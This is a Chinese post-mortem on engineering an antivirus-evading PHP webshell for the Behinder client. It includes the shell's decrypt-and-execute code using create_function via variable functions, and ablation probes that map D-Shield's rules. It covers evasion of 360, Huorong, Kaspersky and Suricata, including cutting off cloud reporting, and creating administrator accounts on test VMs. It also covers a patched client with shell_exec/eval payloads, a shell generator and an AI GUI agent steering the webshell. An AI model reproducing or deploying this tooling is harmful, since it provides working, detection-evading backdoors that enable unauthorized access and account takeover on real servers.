# PHP 免杀复盘笔记——一个通杀壳从设计到五引擎全绿、冰蝎 GUI 直连

这篇是写给之后的自己（或者接手的同事）的复盘：PHP 通杀壳这个项目，目标是什么、壳是怎么一步步设计出来的、五家引擎检测时各自发生了什么、流量层怎么验证、冰蝎 GUI 最后怎么直连的。过程中的翻车和坑都留在原地，不修饰。

## 背景与目标

目标一句话：一个 PHP 壳文件，同一样本过 D 盾、河马、360、火绒、卡巴（KES）五家，并且在三台虚机上真实建号进管理员组。成功标准也是用户定的，就一句："必须要创建成功用户才算。"

当前主用的壳是 `downloads\dshield-tests\a-round2e\a_round2_form_encresp.php`，3810 字节 38 行，MD5 `E22F65803E0BA14B46661C807C7ABF3A`，是加了响应加密的 v5；前一代 v4 是明文响应版 `downloads\fresh\sample13_a_round2_form.php`，MD5 `914F5EA693EFDBF936C056292C15A442`。密码 `rebeyond`，AES key 取 `md5("rebeyond")` 前 16 位，即 `e45e329feb5d925b`。承载用 vm1 phpstudy 栈的 PHP 7.3.4，当前快照的起法是 `php.exe -S 0.0.0.0:8085 -t C:\vt`。客户端两套：二开冰蝎 GUI（内置翻译层，第四节细说），以及协议级驱动的 `work\kaba-connect\kaba2_php.php`（pong / adduser / raw 三个动作）。

三台虚机的画像：vm1（192.168.142.137，机器名 DESKTOP-EJU536H，360，实时防护+入侵防护全开）；vm2（192.168.142.138，火绒，是 vm1 的克隆，所以机器名相同）；vm3（192.168.142.139，机器名 DESKTOP-2ABIUPI，KES，装的时候就没开 KSN）。

## 一、壳是怎么设计出来的

### 先搞清楚官方壳为什么死

冰蝎官方 PHP 壳本身只是个通用加载器，功能全在流量里：客户端把 PHP 代码 `base64(AES-CBC(key, 零IV))` 后 POST 过来，壳用 `openssl_decrypt` 解出 `func|params`，`explode('|')` 分开，走执行器（invoke 类 / 变量函数）间接求值，key 就是 `md5(密码)[:16]`。协议细节单独画过图，在 `免杀记录/冰蝎4协议解析流程图.md`。

第一批实验是把 14 个官方/变形样本丢给 D 盾做基线，全有分：s0 原版壳 5 分"已知后门"；s4 create_function 变形被点名 3 分"(内藏)变量函数(create_function)"；s12 变量函数变形 3 分"可疑eval"；s1/s2 invoke 类 2 分"可疑eval"。河马 v27 对这批全部未检出。火绒的反应最有意思：原版壳直接隔离，invoke 类也隔离（`call_user_func`/`__invoke` 的语义组合），但变量函数变形反而存活。

把三家的反应摆在一起，结论就出来了——它们的签名互相错开：360 盯执行器语义但放行 invoke 类；火绒盯 `call_user_func`/`__invoke` 组合但放行变量函数；D 盾把两种执行器形态都点名（3 分）。逐引擎躲签名是打地鼠，唯一的出路是把"执行器"本身从文件里拿掉。

### 摸清 D 盾的规则：21 发消融探针

动手写壳之前，先用 21 发消融探针（`downloads\dshield-tests\a-probe*`）把 D 盾认什么、认几分，一发一发试了出来（明细在 `D盾/dshield.md` §6.1）：

- `(内藏)变量函数(create_function)`，3 分——常量折叠后解析出执行器形态，chr 链、点拼接全被还原
- `(内藏)变量函数后门 get_defined_functions()`，3 分——运行时筛函数名也会被模拟执行
- `可疑eval`，3 分——`eval(` 字面
- `(内藏)变量函数:$var("php://input")`，1~2 分——变量函数加可折叠参数（裸读 body）
- `可疑文件`，1~2 分——结构性泛可疑（XOR 循环、b64 分支、raw-reader 回退）
- `openssl` 标签，1 分——`openssl_decrypt` 字面词

归纳成一句话，这条决定了整个壳的设计：

> D 盾的模拟器能还原文件内的一切构造——chr 链、点拼接、循环、`get_defined_functions` 筛选、闭包、session 分支、base64 往返，全能模拟执行。唯一还原不了的是解密后的报文。所以敏感字符串要么来自报文（线上才存在），要么在文件里根本不存在。

于是执行器名和 PHP 代码全部走加密报文（wire 协议），文件里只留纯密码学算术。

### 通杀壳逐段讲解（全文 38 行）

```php
<?php
/* 1d6b8e4c9a2f7503 build 3a9e5c1d */          ← 无语义注释（垃圾注释，凑形态）
@error_reporting(0);
@ini_set('display_errors','0');                 ← 输出洁净（360 轮教训：display_errors 污染响应体）
session_start();
$kx8hb='e45e329feb5d925b';                      ← key 明文字面——P5 探针实测 0 分（密钥隐藏无必要）
$_SESSION['k']=$kx8hb; session_write_close();   ← session 分支占位（官方形态残留，无害）
```

开头几行没什么玄机：`1d6b8e4c...` 那行是无语义垃圾注释，纯凑形态；`display_errors` 关掉是 360 轮吃过的亏——报错会污染响应体，客户端解析就乱了。`$kx8hb` 直接明文写 key，是探针验证过的取舍（21 发里的 P5 那一发专门试了 key 明文字面：0 分，密钥藏着掖着没有收益）。`$_SESSION['k']` 两行是官方壳的形态残留，session 分支占位，无害。

**① 纯 PHP AES-128-CBC 解密**。约 9 行核心算术，不带任何 crypto 字面：

| 函数 | 作用 | 为什么不触发规则 |
|---|---|---|
| `gx8($a,$b)` | GF(2⁸) 乘法（x⁸+x⁴+x³+x+1 域，`0x1b` 约减） | 普通位运算 |
| `rl8($v,$n)` | 循环左移 | 同上 |
| `tb0()` | 运行时生成 S 盒：先造对数/指数表（生成元 3），S 盒 = 求逆 + 仿射 `^rl8(1)^rl8(2)^rl8(3)^rl8(4)^0x63` | 零常量表——AES 标准表特征不存在 |
| `kd128($key)` | 密钥扩展（44 列，Rcon 内联数组） | 同上 |
| `ark2/isr2/isub2/imc2/decblk2` | 轮函数：加轮密钥/逆行移位/逆字节替换/逆列混合/整块解密 | 与 openssl_encrypt 全用例字节级一致（`work\dshield\aeslib_verify.php` ALL PASS） |
| `pd7($data,$key)` | CBC 拼装 + PKCS7 剥除 | 不带 openssl 字面，躲开那条 1 分规则 |

这一段的要点是零常量表：S 盒运行时用对数/指数表（生成元 3）加仿射变换现场生成，AES 标准表特征在文件里根本不存在。整块解密和 `openssl_encrypt` 做过全用例字节级比对（`work\dshield\aeslib_verify.php`，ALL PASS）。

**② 自实现 base64**。`cb64($in)` 解码、`cb64e($data)` 编码（响应加密用）。字符表 + `strpos` + 位缓冲循环，表内无关键字，D 盾那条 `关键字:base64_decode` 自然不命中。

**③ wire 执行器**。本壳的灵魂，静态 0 分的关键：

```php
$bd5=$_POST['d'];                     // ① form 字段读取——不是 php://input（D 盾 2 分）
$pt6=pd7(cb64($bd5),$kx8hb);          // ② 自实现 base64 → 纯 PHP AES 解密
$pl3=explode('|',$pt6);               // ③ 管道分割：func|code
$fn9t=$pl3[0]; $cd4r=$pl3[1];
if(function_exists($fn9t)){           // ④ 守卫：函数名必须真实存在（防垃圾报文）
    ob_start();
    $lm7e=$fn9t('',$cd4r);            // ⑤ create_function —— 但这两个字面都在解密后的报文里，
    $lm7e();                          //    文件里只有 $fn9t 变量函数调用
    $ob=ob_get_clean();
```

wire 协议的意思：客户端把执行器名（`create_function`）和 PHP 代码一起放进 AES 报文发过来，报文解开后是 `create_function|<code>`。D 盾还原不了报文，所以文件里只有 `$fn9t` 这个变量函数调用，`create_function` 这个词在文件里零出现。

**④ 响应加密**（v5 新增，防流量明文回显）：

```php
    $t=bhx($ob).'ZZZZ';                              // ⑥ 输出 hex 化 + 4 个 Z 终止符
    $t=$t.str_repeat(chr(0),16-(strlen($t)%16));     //    0x00 填充到 16 倍数
    echo bhx(pd7r($t,$kx8hb));                       // ⑦ pd7r = CBC-Dec 不剥填充 → hex 输出
}
```

这里是复用已有的解密轮来做"加密"：`pd7r` 和 `pd7` 唯一区别是不剥 PKCS7 填充，数学上客户端对响应做一次 CBC-Enc(NoPadding) 就是逆变换，还原原文。不用 `openssl_encrypt` 是为了省一个 crypto 函数字面；输出用 hex 不用 base64，是因为 hex 串遇 `Z` 天然可截断——客户端的四步恢复在流量一节讲。

## 二、逐引擎检测：实际发生了什么

壳定型之后就是验货，按先本地、后在线、再虚机的顺序过五家。

### D 盾：先校准，再扫

D 盾走本地 CLI：v2.1.8.9，规则库 20261024193332，外面套了 `work\dshield\dshield_check.py`，本质是调 `D_Safe_Manage.exe /s <目录> /l <日志> /o`，零上传零账号。

第一步不是扫马，是校准（A0，防假阳性）：`downloads\dshield-tests\calib\` 放五个 hello world 扫一遍，`统计: 扫描文件:5 可疑:0`——干净文件在这版规则下是真 0 分，之后说"0 条目"才有底气。官方基线就是前面形态分实验那 14 个样本，全有分，引擎杀伤力是真的。然后才扫通杀壳：

![D 盾 CLI 扫描结果：0 条目](assets/01-dshield-scan.png)

`扫描文件:1 可疑:0`，A0 校准后的真 0，复扫多次一致，日志在 `dshield_scan_log.txt`。

### 河马在线：上传即出报告，判读有陷阱

河马走 n.shellpub.com（rule v27），单文件打成 zip 上传，报告页 tid `de7e3eba-3c67-4502-a196-00d3f57d7cc3`：

![河马在线报告页](assets/03-hippo-report.png)

`summary: "0/0/1"`——0 后门 / 0 疑似 / 1 文件，`style: success`，未检出。判读上有个陷阱：干净报告的 counts 里只有 `ac` 没有 `bc`，写脚本用正则抠两个数会显示 `?/?`，要以 summary + style 为准。

一个 OPSEC 提醒：河马会把样本上传进它的库，同一变体进过河马库之后，不要再拿去给其他引擎做严格测试。

### 360（vm1）：隔离、落盘、承载、连通、建号

360 这台流程最长，现场取证：

![360 虚机取证](assets/04-vm1-360-evidence.png)

**隔离先行**。Tools 通道执行 `route delete 0.0.0.0 mask 0.0.0.0 <gw>`，再把 DNS 指到 127.0.0.1——出站 53 端口（DNS）一起掐死，环境里记作 OUT53=False。目的只有一个：断云查杀，别让样本在云端被特征化。

**落盘**。壳推到 `C:\vt\`，观察 65 秒以上，宿主和虚机 MD5 一致。这里翻过车：`vm_push_file` 走的 iwr 下载通道会被 360 拦，"写入即消失"，一开始差点误判成查杀——换 Tools/本机写入解决。

**承载**。`php.exe -S 0.0.0.0:8085 -t C:\vt`，用 `cmd /c start /min` 分离启动。不用 Start-Process 的原因：WinRS 会话结束会把它的子进程一并带走。

**协议连通**。kaba2 pong 回 `PONGKABA2OK`；raw 发任意代码实测回显 `7.3.4@C:\vt`。

![kaba2 协议连通实测](assets/02-kaba2-pong.png)

**建号**。kaba2 adduser 走 COM/ADSI（Apache fcgid 承载 + `php_com_dotnet.dll`），建 `t_360a2` 进 Administrators，`Get-LocalGroupMember` 独立验证过（证据存档见 `360/php.md` §10）。

顺带摸清了 360 的检测模型：命令行防火墙拦 `net */add`、`schtasks /create` 这类组合命令；但 API 行为层不设防，Sam API 直连无告警，所以 COM/ADSI 全程无阻断。

一个运维发现（2026-11-21）：php -S 承载下 `com_dotnet` 扩展加载不了（`EXT:false`）——phpstudy 的 ini 是给 fcgid 通道用的，CLI server 要 `php -c <ini>` 显式指定。历史上的建号证据都是在 Apache fcgid 承载下取得的。

### 火绒（vm2）：先翻车，后突破

火绒这台先给我上了一课。第一轮扫出来"全灭"，差点就此下结论。复盘发现是通道问题：`vm_push_file` 的 iwr 下载通道写入即消失，文件根本没落地，这不叫查杀。正确方法：VM 本机 PowerShell 写入 + 纯文本金丝雀对照。按这个方法重测，结论纠正过来：原版壳和 invoke 免杀版是真灭，金丝雀活得好好的。

然后是消融定位。两版被杀样本的执行器相同（`__invoke` + `eval` + `call_user_func`），说明火绒盯的是语义组合（疑 QVM 引擎），不是单点关键字。生成器新增"变量函数间接调用"执行器之后突破。

通杀壳落盘存活（隔离先行 + 65s+，MD5 一致）→ PONG PASS → `t_hra2` 建号（脚本幂等重试，回显 `U-EXISTS;GROUP-ADDED`）→ 独立验证（证据存档见 `火绒/php.md` §9）。隔离区近 8 分钟零新增——行为层没有拦 COM/ADSI。

### 卡巴 KES（vm3）：规矩先立好

KES 启发式和 System Watcher 都开着，第一件事是断 KSN——云查杀一上报，样本会全网拉黑。安装时直接拒绝 KSN，装完再关云防护。

之后是标准流程：落盘存活（隔离先行）+ PONG PASS（证据存档见 `卡巴斯基/php.md`）→ `t_ksa2` 建号，回显 `U-CREATED;GROUP-ADDED;END`，组员列表里是 `DESKTOP-2ABIUPI\t_ksa2 [Local]`（建号证据同在该文档）。

到这里五引擎闭环。成功标准只有用户那一句"必须要创建成功用户才算"——t_360a2 / t_hra2 / t_ksa2 三台全部进 Administrators，达成。

## 三、流量层

### 官方冰蝎流量（对照基线）

```
POST /shell.php  (body = base64(AES-CBC(key,0IV)(payload 代码)))   ← 一行裸 base64
响应 = base64(AES(输出))                                          ← 官方响应同样加密
```

特征面：裸 base64 body、UA 随机池、无参数名。ET Open 里没有冰蝎专项规则（grep 0 条）。

### 通杀壳的 wire 流量与四步恢复

请求：

```
POST /a_round2_form_encresp.php
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
d=urlencode(base64(AES-128-CBC(key,0IV,PKCS7)("create_function|<PHP代码>")))
```

响应（v5 加密）：

```
hex( AES-CBC-Dec(key,0IV)( hex(输出)+"ZZZZ"+0x00填充 ) )
```

客户端四步恢复（kaba2 和二开翻译层同款）：① hex 解码响应得 Y；② 对 Y 做 CBC-Enc(key, 0IV, NoPadding) 得 t；③ t 是 ASCII hex 串，截到第一个非 hex 字符（Z 终止符）；④ hex 解码得输出。

踩坑记一笔：第③步不能再用 hexDecode——t 的字节本身就是 ASCII hex 串，`504f` 在这里是字符不是字节。壳端填充是 `.'ZZZZ'` 加 0x00 补齐到 16 倍数，Z 之前的 hex 长度必然是偶数，截断安全。

### Suricata 回放：0 告警，金丝雀证明流水线有效

流水线：宿主 pktmon（Win11 内置，管理员跑）抓包 → `pktmon etl2pcap` 转 pcapng → WSL Ubuntu-26.04 的 Suricata 8.0.3 回放（ET Open 全量 69,533 条规则）。关键配置：HOME_NET / EXTERNAL_NET / HTTP_SERVERS 全设 any（地址组覆盖），BPF 只回放 8085。原始包存在 `C:\traffic\phprun.pcapng` 和 `phpcanary.pcapng`。

![Suricata 回放与金丝雀命中](assets/05-suricata.png)

2026-11-21 这轮的结果：通杀壳 pong + canary 两次请求共 18 包，ET Open 0 告警；同批的金丝雀 `GET /?webr00t=test123` 命中 2 条（webr00t P1 + curl UA P2）。金丝雀命中说明流水线本身有效，所以"PHP 通杀壳流量过 ET Open"成立。边界也说清楚：ET Open 没有冰蝎专项规则，0 告警不等于过商业 NDR / ML 模型；要对抗 ML 层还得做行为统计（请求间隔、大小分布、熵）。

### UA 拟真

金丝雀 P2 命中的那条 `ET HUNTING curl User-Agent to Dotted Quad` 专门点名 curl UA。客户端已经换成 Edge 157 全真头库（`work\traffic\browser_headers.php`，GET 导航 / fetch POST 两组模式，同源 Origin/Referer），kaba2 / c5 / c6e / d_send 四个客户端实弹 4/4 PASS。

## 四、冰蝎 GUI 直连：改客户端，不动壳

### 为什么 GUI 直接连不上

静态和行为都过了之后，最后一块是客户端体验：总不能一直靠命令行 kaba2 驱动，得把冰蝎 GUI 接上。客户端是二开冰蝎（`Behinder免杀版\Behinder.jar`，冰蝎 4.1 t00ls 版二开），但 GUI 是对着官方壳设计的，它发的三样东西通杀壳一个都接不住：

- **body 读取**：GUI 发 raw body（官方壳用 `php://input` 读），通杀壳读的是 `$_POST['d']` form 字段，raw body 进不了 `$_POST`
- **协议格式**：官方协议解密后就是 payload 代码本身，通杀壳期望的是 `create_function|<code>` 这种 func|params 结构
- **响应格式**：官方壳的加密格式和 v5 的 hex 链是两套解法

反过来把壳改回 GUI 兼容形态呢？等于 `php://input`（2 分）+ `eval`（3 分）+ 明文响应，免杀全报废。所以解法只有一条：改客户端，壳一个字节不动。

### 翻译层（UniversalTranslator）

在 jar 里加了 `net.rebeyond.behinder.core.UniversalTranslator`，挂在 `ShellService` 的三个收发咽喉点（`parseCommonAction` / `echo` / `eval` 开头）。开关是站点级自定义请求头 `X-Universal: php|jsp|ashx`，翻译层每次发送前把这个头从请求里剥掉，不会落到线上。流量路径：GUI 官方面板 → 翻译层 → 通杀壳线上协议 → 壳。壳文件零改动，MD5 不变，五引擎结论不失效。

三个语言分支的翻译差异：

| 面板 | 翻译层发出 | 响应恢复 |
|---|---|---|
| 连接测试 Echo | PHP:`create_function\|echo b64(...)`；JSP/ashx:`echo <随机串>` | JSP 直接 b64 解；PHP/ashx 四步 |
| 基本信息 | PHP:uname/cwd/盘符探测（`,` 分隔）；JSP/ashx:`echo %PROCESSOR_ARCHITECTURE%;%CD%` | 双层 JSON（value 为 b64，仿官方壳） |
| 命令执行 Cmd | PHP:`shell_exec(base64_decode(cmd)) 2>&1`；JSP/ashx:整串命令（壳端 cmd /c） | 同上 |
| 代码执行 Eval | 仅 PHP：`eval(base64_decode(src))` | 同上 |
| 文件/数据库等 | fail 提示（命令壳无此能力） | — |

写实现时踩了四个坑，记给以后改代码的自己：

1. 壳端 `explode('|')` 取 `[1]`，code 里禁止出现 `|`，一律 b64 包装
2. JSP/ashx 壳端已经是 `cmd /c` 整串执行，翻译层不得再嵌套一层 `cmd /c`
3. 壳响应四步恢复的第③步是"截取 ASCII hex 前缀"，不是 hexDecode（原因见流量一节）
4. AES key = `currentKey.substring(0,16)`，所以站点密码必须填 `rebeyond`

### 编译与部署

![翻译层编译部署](assets/09-build-translator.png)

```bash
# 编译（openjdk17 --release 11：jar 内 javafx 类是 major 55）
javac -encoding UTF-8 --release 11 -cp Behinder免杀版/Behinder.jar -d work/univ-build/out \
      work/decompiled-src/net/rebeyond/behinder/core/UniversalTranslator.java \
      work/decompiled-src/net/rebeyond/behinder/core/ShellService.java
# 备份 + 替换
cp Behinder免杀版/Behinder.jar Behinder免杀版/Behinder.jar.bak-20261120
cd work/univ-build/out && jar uf Behinder免杀版/Behinder.jar \
      net/rebeyond/behinder/core/ShellService.class net/rebeyond/behinder/core/UniversalTranslator.class
# 冒烟（脱离 GUI 直接驱动 ShellService）
java -cp out;Behinder.jar Smoke2 http://192.168.142.137:8085/a_round2_form_encresp.php php php
```

`ShellService.java` 是 CFR 反编译产物（1465 行），一次编译通过；lambda 编译成 invokedynamic，jar 里原来的匿名内部类成了孤儿类，无影响。

### GUI 实测

![冰蝎站点列表](assets/06-gui-list.png)

步骤：

1. 添加/编辑站点：URL `http://192.168.142.137:8085/a_round2_form_encresp.php`，密码 `rebeyond`，类型 php
2. "请求信息-自定义请求头"加一行 `X-Universal: php`（jsp/ashx 壳换对应值）
3. 双击站点连接，doConnect 走翻译层 echo

![GUI 连接成功](assets/07-gui-connected.png)

基本信息页显示 `UniversalShell connected`——这是翻译层构造的 HTML；状态栏 `[OK]连接成功，基本信息获取完成`。

![GUI 执行 whoami](assets/08-gui-whoami.png)

命令执行 tab 输 `whoami`，回显 `desktop-eju536h\vm`，状态栏 `[+]命令执行成功`。文件管理、数据库这些面板会明确提示"通用免杀壳仅支持命令执行"——命令壳没这个能力，不硬撑。

### 进阶：免杀Webshell 生成器改写

冰蝎「免杀Webshell」面板的生成逻辑后来整体重写为通杀壳引擎：PHP tab 直接产出本文这只壳（jar 内嵌模板
`php_univ.php` = a-round2e 原文，生成时随机化 14 个函数名/9 个变量名、key 按密码重写、响应加密可开关），
JSP/ASPX/CSharp 三个 tab 改为内置对应通杀壳成品模板（c6e/d3/d3b）+ 标识符随机化 + key 重写；
旧模板（invoke/assert 执行器、php://input raw reader、JSP 网页马、链式直调）全部删除。
固定名模式可逐字节复现 a-round2e 原件（MD5 一致），生成变体 D 盾 0 条目、三语言部署实测 whoami 全通。
明细与验证矩阵见 `通杀马清单.md`「免杀Webshell 生成器改写」一节。

### 进阶：让 UFO 接管冰蝎

最后顺手把 UFO（微软开源 GUI agent，`D:\desk\tools\UFO`）接上来。部署时修了官方探针一个 bug：模型不支持 json_schema 时回纯文本，pydantic 直接崩，在 `ufo/llm/openai.py` 补了兜底 except。视觉模型 glm-5.3 走 wb-proxy（和 ZCode 同一条通道），并注册成 ZCode 的 MCP 工具（`ufo-windows`：run_task / last_result / sync_config），配置同步脚本在 `work\univ-build\sync_ufo_config.py`。

![UFO 接管冰蝎的任务轨迹](assets/10-ufo-task.png)

```
.venv/Scripts/python.exe -m ufo --task bingxie5 -r "点击『命令执行』标签；点击命令输入框；
  输入 whoami；按回车执行；确认输出区显示结果"
```

AppAgent 5 步全部成功，whoami 回显拿到。经验：任务描述拆成短句成功率显著更高，HostAgent 偶发会提前 FINISH。

## 五、复现速查

```bash
# 1) D 盾
python work\dshield\dshield_check.py work\dshield\scan_target        # → 0 条目
# 2) 河马：单文件 zip 上传 n.shellpub.com → summary 0/0/1
# 3) VM 部署（360 例）
vmctrl vm_powershell: Tools/iwr 推壳到 C:\vt → cmd start 分离启动 php -S 8085 → 防火墙放行
# 4) 协议连通
php work\kaba-connect\kaba2_php.php pong  http://192.168.142.137:8085/a_round2_form_encresp.php
# 5) 建号（Apache fcgid 承载 + com_dotnet 启用）
php work\kaba-connect\kaba2_php.php adduser http://... t_xxx          # + 独立验证 Get-LocalGroupMember
# 6) 流量层
pktmon start → 产生流量 → pktmon stop/etl2pcap → WSL suricata 回放（金丝雀同批）
# 7) GUI 直连
二开冰蝎：密码 rebeyond + 自定义头 X-Universal: php → 双击站点 → 命令执行
```

其他语言（ashx / JSP / ASPX）的通杀马交付物和进度统一记在 `免杀记录/通杀马清单.md`。
